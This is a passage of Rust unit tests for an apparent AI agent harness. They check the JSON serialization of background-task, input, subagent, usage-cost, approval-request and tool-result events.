                BgStateItem {
                    kind: BgStateItemKind::Agent,
                    source: None,
                    id: "call_1".into(),
                    label: "reviewer".into(),
                    age_secs: 12,
                    idle_secs: Some(3),
                    target: None,
                },
                BgStateItem {
                    kind: BgStateItemKind::Monitor,
                    source: Some(BgStateSource::Session),
                    id: "0000000a".into(),
                    label: "watch tests".into(),
                    age_secs: 34,
                    idle_secs: None,
                    target: Some("monitor:session:0000000a:1767225600000".into()),
                },
                BgStateItem {
                    kind: BgStateItemKind::Monitor,
                    source: Some(BgStateSource::Bridge),
                    id: "0000000b".into(),
                    label: "bridge watch".into(),
                    age_secs: 5,
                    idle_secs: Some(5),
                    target: Some("monitor:bridge:0000000b:1767225605000".into()),
                },
            ]),
            queued: Some(0),
            omitted: Some(0),
        };
        assert_eq!(
            serde_json::to_string(&ok).unwrap(),
            r#"{"type":"bg_state","input_id":"b1","state":"ok","items":[{"kind":"agent","id":"call_1","label":"reviewer","age_secs":12,"idle_secs":3},{"kind":"monitor","source":"session","id":"0000000a","label":"watch tests","age_secs":34,"target":"monitor:session:0000000a:1767225600000"},{"kind":"monitor","source":"bridge","id":"0000000b","label":"bridge watch","age_secs":5,"idle_secs":5,"target":"monitor:bridge:0000000b:1767225605000"}],"queued":0,"omitted":0}"#
        );
        assert_eq!(ok.type_name(), "bg_state");
        let unavailable = Event::BgState {
            input_id: "b2".into(),
            state: BgStateKind::Unavailable,
            items: None,
            queued: None,
            omitted: None,
        };
        assert_eq!(
            serde_json::to_string(&unavailable).unwrap(),
            r#"{"type":"bg_state","input_id":"b2","state":"unavailable"}"#
        );
        assert_eq!(unavailable.type_name(), "bg_state");
    }

    #[test]
    fn bg_stopped_serializes_every_outcome() {
        for (outcome, name) in [
            (BgStopOutcome::Stopping, "stopping"),
            (BgStopOutcome::AlreadyFinished, "already_finished"),
            (BgStopOutcome::NotFound, "not_found"),
            (BgStopOutcome::Unavailable, "unavailable"),
        ] {
            let event = Event::BgStopped {
                input_id: "s1".into(),
                target: "monitor:session:0000000a:1767225600000".into(),
                outcome,
            };
            assert_eq!(
                serde_json::to_string(&event).unwrap(),
                format!(
                    r#"{{"type":"bg_stopped","input_id":"s1","target":"monitor:session:0000000a:1767225600000","outcome":"{name}"}}"#
                )
            );
            assert_eq!(event.type_name(), "bg_stopped");
        }
    }

    /// chela#1013 AC-A6: each input event serializes with its snake_case names and no
    /// text, and `process_start` names `input_events` only when it is on.
    #[test]
    fn input_events_serialize_and_process_start_flag_is_absent_when_off() {
        let received = Event::InputReceived {
            input_seq: 3,
            disposition: InputDisposition::SteerAsPrompt,
            waiting: 2,
        };
        assert_eq!(
            serde_json::to_string(&received).unwrap(),
            r#"{"type":"input_received","input_seq":3,"disposition":"steer_as_prompt","waiting":2}"#
        );
        assert_eq!(received.type_name(), "input_received");
        let taken = Event::InputTaken {
            input_seq: 3,
            source: InputSource::Steer,
            kind: InputKind::Command,
            waiting: 0,
        };
        assert_eq!(
            serde_json::to_string(&taken).unwrap(),
            r#"{"type":"input_taken","input_seq":3,"source":"steer","kind":"command","waiting":0}"#
        );
        assert_eq!(taken.type_name(), "input_taken");
        for (d, name) in [
            (InputDisposition::Queue, "queue"),
            (InputDisposition::Stop, "stop"),
            (InputDisposition::Steer, "steer"),
            (InputDisposition::SteerRejected, "steer_rejected"),
        ] {
            assert_eq!(serde_json::to_value(d).unwrap(), name);
        }
        assert_eq!(serde_json::to_value(InputSource::User).unwrap(), "user");
        assert_eq!(serde_json::to_value(InputSource::Wake).unwrap(), "wake");
        assert_eq!(serde_json::to_value(InputKind::Turn).unwrap(), "turn");
        assert_eq!(serde_json::to_value(InputKind::Skip).unwrap(), "skip");
        assert_eq!(serde_json::to_value(InputKind::Quit).unwrap(), "quit");
        assert!(json_of(&process_start(false)).get("input_events").is_none());
        assert_eq!(json_of(&process_start(true))["input_events"], true);
    }

    #[test]
    fn t_spawn_decision_wire_round_trip() {
        let event = Event::SpawnDecision {
            attempt_id: "call-1".into(),
            source: "model".into(),
            chosen: "fork".into(),
            reason: "stop".into(),
            downgraded_to: "refused".into(),
        };
        let wire: serde_json::Value =
            serde_json::from_str(&serde_json::to_string(&event).unwrap()).unwrap();
        assert_eq!(
            wire,
            serde_json::json!({"type":"spawn_decision", "attempt_id":"call-1", "source":"model", "chosen":"fork", "reason":"stop", "downgraded_to":"refused"})
        );
        assert_eq!(event.type_name(), "spawn_decision");
    }

    /// chela#750: the linkage fields are on the wire, and absent when unset so an
    /// ordinary process's `process_start` is byte-for-byte what it was.
    #[test]
    fn subagent_events_serialize_and_process_start_links_parent() {
        let start = Event::ProcessStart {
            model: "m".to_string(),
            provider: None,
            cwd: "/".to_string(),
            version: "0".to_string(),
            interactive: false,
            pictures: false,
            skill_count: 0,
            skills: Vec::new(),
            instructions: Vec::new(),
            mcp_server_count: 0,
            mcp_servers: Vec::new(),
            mcp_servers_unlisted: 0,
            parent_call_id: Some("toolu_1".to_string()),
            input_events: false,
            facts: Default::default(),
        };
        assert_eq!(json_of(&start)["parent_call_id"], "toolu_1");
        let plain = Event::ProcessStart {
            parent_call_id: None,
            input_events: false,
            facts: Default::default(),
            model: "m".to_string(),
            provider: None,
            cwd: "/".to_string(),
            version: "0".to_string(),
            interactive: false,
            pictures: false,
            skill_count: 0,
            skills: Vec::new(),
            instructions: Vec::new(),
            mcp_server_count: 0,
            mcp_servers: Vec::new(),
            mcp_servers_unlisted: 0,
        };
        assert!(json_of(&plain).get("parent_call_id").is_none());
        let begin = Event::SubagentStart {
            call_id: "toolu_1".to_string(),
            subagent_type: "code-reviewer".to_string(),
            model: "agent/sonnet".to_string(),
            child_agent_id: "chela.code-reviewer".to_string(),
        };
        let v = json_of(&begin);
        assert_eq!(v["type"], "subagent_start");
        assert_eq!(v["subagent_type"], "code-reviewer");
        assert_eq!(begin.type_name(), "subagent_start");
        let end = Event::SubagentEnd {
            call_id: "toolu_1".to_string(),
            status: "timeout".to_string(),
            duration_secs: 1.5,
            cost_usd: None,
            child_log: None,
            reason: Some("the child timed out".into()),
        };
        let v = json_of(&end);
        assert_eq!(v["type"], "subagent_end");
        assert_eq!(v["status"], "timeout");
        assert_eq!(v["reason"], "the child timed out");
        assert!(v.get("cost_usd").is_none());
        // chela#65 item 8b: the wire shape of `subagent_progress` is fixed.
        let progress = Event::SubagentProgress {
            call_id: "toolu_1".to_string(),
            state: "running".to_string(),
            tools: 7,
            last_tool_kind: "read".to_string(),
            elapsed_secs: 42.5,
        };
        let v = json_of(&progress);
        assert_eq!(progress.type_name(), "subagent_progress");
        let mut keys: Vec<&str> = v.as_object().unwrap().keys().map(String::as_str).collect();
        keys.sort_unstable();
        assert_eq!(
            keys,
            [
                "call_id",
                "elapsed_secs",
                "last_tool_kind",
                "state",
                "tools",
                "type"
            ]
        );
        assert_eq!(v["type"], "subagent_progress");
        assert_eq!(v["call_id"], "toolu_1");
        assert_eq!(v["state"], "running");
        assert_eq!(v["tools"], 7);
        assert_eq!(v["last_tool_kind"], "read");
        assert_eq!(v["elapsed_secs"], 42.5);
    }
}

#[cfg(test)]
mod usage_event_tests {
    use super::*;

    /// chela#758: wire shape of `provider_usage` (verbatim / marked missing) is pinned
    /// end to end in crates/chela/tests/usage_events.rs.
    #[test]
    fn totals_sum_calls_and_count_missing_ones() {
        let mut totals = UsageTotals::default();
        assert_eq!(totals.nonempty(), None, "no call -> no usage object");
        totals.add(Some([u32::MAX, 1, 2, 3]));
        totals.add(None);
        totals.add(Some([u32::MAX, 1, 2, 3]));
        let totals = totals.nonempty().expect("calls were summed");
        assert_eq!(
            totals.input_tokens,
            2 * u64::from(u32::MAX),
            "u64 sums do not wrap"
        );
        assert_eq!((totals.calls, totals.usage_missing_calls), (3, 1));
        let end = serde_json::to_value(Event::TaskEnd {
            task_number: 1,
            turns: 1,
            cost_usd: Some(0.0),
            duration_secs: 1.0,
            exit_reason: None,
            usage: None,
        })
        .expect("serialize");
        assert!(
            end.get("usage").is_none(),
            "absent usage leaves the wire unchanged"
        );
    }

    /// chela#869: a close with calls but nothing priced is unknown; with some unpriced or
    /// missing calls beside priced ones it is partial.
    #[test]
    fn usage_totals_know_partial_and_unknown_cost() {
        let totals = |calls, usage_missing_calls, unpriced_calls| UsageTotals {
            calls,
            usage_missing_calls,
            unpriced_calls,
            ..UsageTotals::default()
        };
        assert_eq!(
            totals(0, 0, 0).known_cost(0.0),
            Some(0.0),
            "no call: real 0"
        );
        assert_eq!(totals(2, 0, 0).known_cost(1.5), Some(1.5));
        assert_eq!(totals(2, 0, 2).known_cost(0.0), None, "all unpriced");
        assert_eq!(totals(2, 2, 0).known_cost(0.0), None, "all usage-missing");
        assert_eq!(totals(3, 1, 1).known_cost(1.0), Some(1.0), "one priced");
        assert!(totals(3, 1, 0).is_partial() && totals(3, 0, 1).is_partial());
        assert!(!totals(3, 0, 0).is_partial());
        assert_eq!(totals(3, 1, 1).priced_calls(), 1);
    }

    /// chela#869: the running tally is exact only while every close was exact.
    #[test]
    fn cost_tally_marks_unknown_and_partial_closes() {
        let totals = |calls, usage_missing_calls, unpriced_calls| UsageTotals {
            calls,
            usage_missing_calls,
            unpriced_calls,
            ..UsageTotals::default()
        };
        let mut t = CostTally::default();
        assert_eq!(t.label(), "$0.00");
        t.add(None, None); // a turn without a call
        assert_eq!((t.known(), t.partial), (Some(0.0), false));
        t.add(None, Some(&totals(2, 0, 2)));
        assert_eq!(t.label(), "n/a", "only unpriced spend so far");
        t.add(Some(1.25), Some(&totals(1, 0, 0)));
        assert_eq!(t.label(), "$1.25 + n/a");
        let mut p = CostTally::default();
        p.add(Some(2.0), Some(&totals(3, 1, 0)));
        assert_eq!(p.label(), "$2.00 + n/a", "a partial close");
        let mut e = CostTally::default();
        e.add(Some(2.0), Some(&totals(3, 0, 0)));
        assert_eq!(e.label(), "$2.00");
        assert_eq!(cost_label(None, true), "n/a");
        // R3: a legacy close with no usage prices a call only above zero.
        let mut legacy = CostTally::default();
        legacy.add(None, Some(&totals(1, 1, 0)));
        legacy.add(Some(0.0), None);
        assert_eq!(legacy.label(), "n/a", "a legacy 0.0 close prices nothing");
        legacy.add(Some(0.5), None);
        assert_eq!(legacy.label(), "$0.50 + n/a");
    }

    /// chela#869: `cost_usd` / `total_cost_usd` are omitted when unknown, and a priced or free
    /// figure (including 0.0) still serializes as before.
    #[test]
    fn task_and_process_end_omit_cost_when_nothing_priced() {
        let unpriced = UsageTotals {
            calls: 2,
            unpriced_calls: 2,
            ..UsageTotals::default()
        };
        let task = |cost_usd| Event::TaskEnd {
            task_number: 1,
            turns: 1,
            cost_usd,
            duration_secs: 1.0,
            exit_reason: None,
            usage: Some(unpriced),
        };
        let process = |total_cost_usd| Event::ProcessEnd {
            tasks_completed: 1,
            total_cost_usd,
            duration_secs: 1.0,
            exit_code: 0,
            reason: None,
            usage: Some(unpriced),
        };
        let value = |e: Event| serde_json::to_value(e).expect("serialize");
        let unknown = value(task(unpriced.known_cost(0.0)));
        assert!(unknown.get("cost_usd").is_none(), "{unknown}");
        assert_eq!(unknown["usage"]["unpriced_calls"], 2);
        let unknown = value(process(unpriced.known_cost(0.0)));
        assert!(unknown.get("total_cost_usd").is_none(), "{unknown}");
        assert_eq!(value(task(Some(0.0)))["cost_usd"], 0.0, "free stays 0");
        assert_eq!(value(process(Some(0.25)))["total_cost_usd"], 0.25);
    }

    /// chela#1075 B21 3a: the redacted display copy of an approval is additive — omitted when
    /// `None`, present when set, and a frame without it still parses as the same JSON.
    #[test]
    fn approval_request_display_fields_are_optional_on_the_wire() {
        let base = |display: bool| Event::ApprovalRequest {
            id: "t1.0".into(),
            tool: "bash".into(),
            action: "bash: {}".into(),
            action_hash: "h".into(),
            tier: "require_approval".into(),
            rule: "r".into(),
            reason: "why".into(),
            action_display: display.then(|| "bash: [REDACTED:auth]".to_string()),
            reason_display: None,
            hidden_parts: display.then_some(1),
            session_scope: "exact_action".into(),
        };
        let plain = serde_json::to_value(base(false)).unwrap();
        for key in ["action_display", "reason_display", "hidden_parts"] {
            assert!(plain.get(key).is_none(), "{key} omitted: {plain}");
        }
        let shown = serde_json::to_value(base(true)).unwrap();
        assert_eq!(shown["action_display"], "bash: [REDACTED:auth]");
        assert_eq!(shown["hidden_parts"], 1);
        assert!(shown.get("reason_display").is_none(), "{shown}");
        assert_eq!(shown["action"], "bash: {}", "raw action unchanged");
    }

    /// chela#1192 K5: every `approval_request` says what `allow_session` pre-answers, so a UI
    /// can label it truthfully. Additive: the whole minimal frame is pinned.
    #[test]
    fn approval_request_carries_session_scope() {
        let event = Event::ApprovalRequest {
            id: "t1.0".into(),
            tool: "bash".into(),
            action: "bash: {}".into(),
            action_hash: "h".into(),
            tier: "require_approval".into(),
            rule: "r".into(),
            reason: "why".into(),
            action_display: None,
            reason_display: None,
            hidden_parts: None,
            session_scope: "exact_action".into(),
        };
        assert_eq!(
            serde_json::to_value(event).unwrap(),
            serde_json::json!({
                "type": "approval_request",
                "id": "t1.0",
                "tool": "bash",
                "action": "bash: {}",
                "action_hash": "h",
                "tier": "require_approval",
                "rule": "r",
                "reason": "why",
                "session_scope": "exact_action",
            })
        );
    }

    /// chela#1192: a withdrawn approval is announced with its id and why.
    #[test]
    fn approval_cancelled_wire_shape() {
        let event = Event::ApprovalCancelled {
            id: "a1".into(),
            reason: "interrupted".into(),
        };
        assert_eq!(event.type_name(), "approval_cancelled");
        assert_eq!(
            serde_json::to_value(event).unwrap(),
            serde_json::json!({"type": "approval_cancelled", "id": "a1", "reason": "interrupted"})
        );
    }

    /// chela#386: `tool_progress` has one exact wire shape and type name.
    #[test]
    fn tool_progress_wire_shape() {
        let event = Event::ToolProgress {
            id: "t1".into(),
            chunk: "a\nb".into(),
        };
        assert_eq!(event.type_name(), "tool_progress");
        assert_eq!(
            serde_json::to_value(event).unwrap(),
            serde_json::json!({"type": "tool_progress", "id": "t1", "chunk": "a\nb"})
        );
    }

    /// chela#394: each `status` code has one exact wire shape; absent when `None`.
    #[test]
    fn tool_result_status_wire_shapes() {
        let wire = |status: Option<ToolStatus>| {
            serde_json::to_value(Event::ToolResult {
                id: "t1".into(),
                output: "o".into(),
                is_error: true,
                status,
            })
            .unwrap()
        };
        let base = |status: serde_json::Value| {
            serde_json::json!({
                "type": "tool_result", "id": "t1", "output": "o", "is_error": true,
                "status": status,
            })
        };
        assert_eq!(
            wire(Some(ToolStatus::Ok)),
            base(serde_json::json!({"code": "ok"}))
        );
        assert_eq!(
            wire(Some(ToolStatus::Exit { exit: 2 })),
            base(serde_json::json!({"code": "exit", "exit": 2}))
        );
        assert_eq!(
            wire(Some(ToolStatus::Signal { signal: 9 })),
            base(serde_json::json!({"code": "signal", "signal": 9}))
        );
        for (status, code) in [
            (ToolStatus::Timeout, "timeout"),
            (ToolStatus::Interrupted, "interrupted"),
            (ToolStatus::Blocked, "blocked"),
            (ToolStatus::Error, "error"),
        ] {
            assert_eq!(wire(Some(status)), base(serde_json::json!({"code": code})));
        }
        assert_eq!(
            wire(None),
            serde_json::json!({
                "type": "tool_result", "id": "t1", "output": "o", "is_error": true,
            })
        );
    }
}
